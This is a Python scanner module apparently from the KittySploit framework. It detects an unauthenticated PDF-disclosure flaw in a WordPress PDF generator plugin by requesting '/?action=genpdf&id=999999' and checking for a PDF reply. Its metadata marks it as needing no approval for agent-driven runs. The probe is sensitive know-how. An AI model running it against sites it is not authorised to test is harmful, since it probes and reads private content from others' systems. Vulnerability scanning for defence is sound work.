#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""PDF Generator for WP <= 1.6.5 unauth genpdf disclosure (CVE-2026-100519)."""

from __future__ import annotations

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Scanner, Http_client):
    __info__ = {
        "name": "PDF Generator for WP CVE-2026-100519 genpdf disclosure detect",
        "description": (
            "Detects CVE-2026-100519: unauthenticated ?action=genpdf&id= yields "
            "application/pdf for arbitrary post IDs when the plugin surface is present."
        ),
        "author": ["KittySploit Team"],
        "severity": "high",
        "cve": "CVE-2026-100519",
        "references": ["https://nvd.nist.gov/vuln/detail/CVE-2026-100519"],
        "tags": ["web", "scanner", "wordpress", "disclosure", "cve-2026-100519"],
        "agent": {
            "risk": "active",
            "effects": ["network_probe"],
            "expected_requests": 2,
            "reversible": True,
            "approval_required": False,
            "produces": ["risk_signals"],
        },
    }

    def run(self):
        home = self.http_request("GET", "/", allow_redirects=True)
        if not home or int(home.status_code or 0) != 200:
            return False
        if "action=genpdf" not in (home.text or ""):
            return False
        r = self.http_request("GET", "/?action=genpdf&id=999999", allow_redirects=False)
        if not r or int(r.status_code or 0) != 200:
            return False
        raw = r.content or b""
        if b"%PDF-" not in raw[:32] and "%PDF-" not in (r.text or ""):
            return False
        ct = str(r.headers.get("Content-Type", "")).lower()
        if "application/pdf" not in ct:
            return False
        self.set_info(
            severity="high",
            cve="CVE-2026-100519",
            reason="PDF Generator genpdf returned PDF without authentication",
            confidence="high",
        )
        return True